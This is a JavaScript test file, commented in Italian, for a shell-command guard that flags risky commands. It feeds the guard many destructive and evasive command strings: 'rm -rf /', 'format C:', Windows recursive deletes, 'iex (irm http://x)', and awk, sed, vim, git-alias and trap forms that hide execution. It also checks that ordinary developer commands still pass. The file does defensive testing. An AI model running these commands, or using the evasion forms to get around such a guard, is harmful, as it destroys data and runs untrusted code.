/* Riga 196, giro 13. Ogni rinuncia della lettura chiede, mai passa in silenzio.
 * I testi di shell sono dati: nessun comando viene eseguito. */
import assert from 'node:assert/strict'
import test from 'node:test'
import * as p from '../src/kernel/pavimento-comandi.mjs'

const oltreTetto = 'echo ' + 'a'.repeat(140_000)
const chiede = (c, nota = '') => assert.notEqual(p.bloccoDelPavimento(c), null, nota + JSON.stringify(c.length > 300 ? c.slice(-300) : c))
const passa = (c) => assert.equal(p.bloccoDelPavimento(c), null, JSON.stringify(c))
const inSh = (c) => `sh -c '${c.replace(/'/gu, "'\\''")}'`

test('196 G13-1 PowerShell, iex, cmd e interpreti con programma non fisso chiedono come sh -c', () => {
    chiede('sh -c "$x"')
    const forme = [
        'powershell -c "$x"', 'powershell -c "iex $env:X"', 'pwsh -Command $env:CMD', "pwsh -c 'iex $env:X'", "powershell -Command 'Invoke-Expression $c'",
        "iex ('Remove-Item -R'+'ecurse -Force C:\\')", 'iex $c', 'Invoke-Expression $c', 'iex (irm http://x)', "iex 'Remove-Item -Recurse -Force C:\\'",
        'python3 -c "$x"', 'node -e "$x"', 'perl -e "$x"', 'ruby -e "$x"', 'php -r "$x"', 'deno eval "$x"', 'lua -e "$x"', 'python -c "import os; $x"',
        'call %x%', 'call %x% /s /q C:\\', '%x% /s /q C:\\', 'cmd /c %x%', 'cmd /c "%x% /s /q C:\\"', 'cmd /v:on /c "set x=rd&& !x! /s /q C:\\"',
        'powershell -c "rm -r -fo $env:USERPROFILE"', 'for /f %i in (list) do rd /s /q %i',
    ]
    for (const c of forme) {
        chiede(c, 'diretto ')
        chiede(inSh(c), 'dentro sh -c ')
        chiede(oltreTetto + '\n' + c, 'oltre il tetto ')
    }
})

test('196 G13-2 xargs con un nome di comando non fisso chiede (M20)', () => {
    for (const c of ['xargs $c -rf /', 'echo / | xargs $c -rf', 'xargs "$cmd" < l', 'find . -print0 | xargs -0 $c', 'xargs -n1 ${a[0]} -rf']) chiede(c)
})

test('196 G13-3 programmi che eseguono comandi scritti nel loro codice', () => {
    const forme = [
        "trap 'rm -rf /' EXIT", 'trap "rm -rf /" INT TERM', 'trap "$x" EXIT',
        "awk 'BEGIN{system(\"rm -rf /\")}'", "gawk 'BEGIN { system(\"rm -rf ~\") }'", "awk '{system(\"rm -rf \" $1)}' f", "awk 'BEGIN{print \"rm -rf /\" | \"sh\"}'", 'awk "$x" f',
        "sed 'e rm -rf /' f", "sed -e '1e rm -rf /' f", "sed 's/.*/rm -rf \\//e' f", "sed -n '/x/e' f", 'sed -e "$x" f',
        "git -c alias.x='!rm -rf /' x", "git -c 'alias.x=!sh -c \"$y\"' x", "git config alias.x '!rm -rf /'",
        "vim -c '!rm -rf /'", "vim -c ':!rm -rf /' f", "nvim +'!rm -rf /'", "vi -c 'silent !rm -rf /'", 'vim -c "$x"',
        "sg root 'rm -rf /'", 'sg root "$x"', 'format C:', 'format C: /q', 'del /f /s /q %APPDATA%', 'rd /s /q %USERPROFILE%', 'rmdir /s /q %SYSTEMDRIVE%\\',
    ]
    for (const c of forme) chiede(c)
    // Le forme equivalenti in chiaro: stesso esito della riga diretta.
    const diretto = p.bloccoDelPavimento('rm -rf /')
    assert.notEqual(diretto, null)
    for (const c of ["trap 'rm -rf /' EXIT", "sed 'e rm -rf /' f", "git -c alias.x='!rm -rf /' x", "vim -c '!rm -rf /'", "sg root 'rm -rf /'", "awk 'BEGIN{system(\"rm -rf /\")}'"]) {
        assert.deepEqual(p.bloccoDelPavimento(c), diretto, c)
    }
})

test('196 G13-4 comandi da sviluppatore senza domande nuove', () => {
    const innocui = [
        'export PATH="$HOME/.local/bin:$PATH"; rm -rf $HOME/.cache/pip', 'printf "%s\\n" "$x"; rm -rf "$HOME/.cache/npm"', 'export NODE_ENV=$MODE; rm -rf $HOME/.cache/x',
        "python3 -c 'print(1)' \"$f\"", "python3 -c 'import sys; print(sys.argv)' a b", 'cmd /c "echo %PATH%"', "node -e 'console.log(1)'", "powershell -c 'Get-ChildItem'", 'pwsh -File build.ps1',
        "awk '{print $1}' f", "awk -F: '{print $1}' /etc/passwd", "sed -n '1,5p' f", "sed -i 's/foo/bar/g' f", "sed 's/e/E/g' f",
        'git config alias.st status', "git -c core.editor=vim commit", "vim -c 'set nu' f", "trap 'rm -f out.tmp' EXIT", 'trap - EXIT', "trap '' INT",
        'date +%Y%m%d', 'echo 100%', 'env -S "node --inspect" app.js',
    ]
    for (const c of innocui) passa(c)
    // G15: col sottoinsieme rovesciato uno script di sed non fisso chiede ($b può chiudere s/// e portare il flag e).
    chiede('sed -i "s/$a/$b/g" f')
    // G18 cura 1: iex nudo legge il testo da eseguire dall ingresso e chiede.
    chiede('iex')
    // La casa ridefinita resta una domanda.
    for (const c of ['export HOME=/; rm -rf $HOME/usr', 'H=HOME; export $H=/; rm -rf $HOME/usr', 'v=HO; declare -n r=${v}ME; r=/; rm -rf $HOME/usr',
        'n=HOME; printf -v "$n" /; rm -rf $HOME/usr', 'read $n <<< /; rm -rf $HOME/usr', 'export "$n"=/; rm -rf $HOME/usr']) chiede(c)
})

test('196 G13-5 i tetti di tempo della lettura (M01, M02, M03)', () => {
    const annida = (n) => 'echo ' + '$(echo '.repeat(n) + 'hi' + ')'.repeat(n)
    passa(annida(3))
    chiede(annida(12))
    passa('echo ' + Array.from({ length: 150 }, (_, i) => `$(echo a${i})`).join(' '))
    chiede('echo ' + Array.from({ length: 250 }, (_, i) => `$(echo a${i})`).join(' '))
    // Oltre otto sostituzioni annidate la riga chiede con una scansione sola, senza otto letture intere.
    const profondo = 'echo ' + '"$(echo $(' .repeat(9) + 'x' + '))"'.repeat(9) + ' ' + '$(echo y) '.repeat(2500)
    const t0 = performance.now()
    chiede(profondo)
    const ms = performance.now() - t0
    assert.ok(ms < 1500, `${ms.toFixed(0)} ms`)
})
